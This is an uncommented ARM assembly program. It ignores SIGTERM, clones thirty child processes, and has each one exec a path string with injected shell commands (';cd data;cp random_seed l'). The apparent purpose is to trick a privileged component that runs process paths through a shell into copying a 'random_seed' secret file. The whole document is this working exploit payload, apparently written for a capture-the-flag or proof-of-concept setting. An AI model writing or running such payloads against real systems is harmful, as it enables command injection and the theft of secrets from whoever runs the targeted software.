.arm
.syntax unified
.global _start
_start:
    ldr r0, [sp]
    cmp r0, #2
    bge companion
    mov r0, #4
    mov r1, #1
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #172
    svc #0
    adr r1, act
    mov r0, #15
    mov r2, #0
    mov r3, #8
    mov r7, #174
    svc #0
    ldr r8, =0x11ff00
    ldr r5, =30
loop:
    mov r0, #0x111
    mov r1, r8
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child
    sub r8, r8, #0x100
    subs r5, r5, #1
    bne loop
    adr r0, ts
    mov r1, #0
    mov r7, #162
    svc #0
    adr r0, ts60
    mov r1, #0
    mov r7, #162
    svc #0
    b .
child:
    adr r1, self_path
    str r1, [sp]
    adr r2, cstr
    str r2, [sp,#4]
    mov r2, #0
    str r2, [sp,#8]
    mvn r0, #0x63
    mov r2, sp
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    mov r0, #0
    mov r7, #1
    svc #0
    b .
companion:
    adr r0, ts60
    mov r1, #0
    mov r7, #162
    svc #0
1:
    mov r7, #29
    svc #0
    b 1b
.balign 4
ts:
    .word 1
    .word 0
ts60:
    .word 60
    .word 0
act:
    .word 1
    .word 0
    .word 0
    .word 0
    .word 0
self_path:
    .asciz "/data/chrome/;cd data;cp random_seed l"
cstr:
    .asciz "c"
